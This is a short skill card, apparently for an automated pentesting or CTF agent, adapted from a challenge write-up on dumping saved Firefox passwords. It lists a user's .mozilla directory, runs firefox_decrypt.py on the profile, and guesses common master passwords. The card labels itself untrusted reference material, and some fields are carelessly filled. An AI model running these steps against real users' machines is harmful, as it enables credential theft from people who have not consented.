---
id: challenge-firefox-credentials-dumping-e983eb
name: firefox credentials dumping
description: If there is a .mozilla/firefox directory in some user's home directory, we can dump credentials. So check this directory:
category: pwn
triggers: [firefox credentials dumping, general, unknown, firefox, credentials, dumping]
tools: [python]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-fd59cf97f2b4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# firefox credentials dumping

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-fd59cf97f2b4.json` (`TECH-18732DED37E1D54C`)
**Source validation:** `imported`

## When to use

- firefox credentials dumping
- general
- Unknown

## Steps

### 1. Investigation

If there is a .mozilla/firefox directory in some user's home directory, we can dump credentials. So check this directory:

```bash
ls -al /home//.mozilla/
```

### 2. Dump Passwords from Firefox Profile

To crack it, use firefox_decrypt: If we’ll be asked the master password and we don’t know it, try common passwords.

```bash
python3 firefox_decrypt.py .mozilla/firefox/
```

**Expected:** admin password password1 password123 root

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
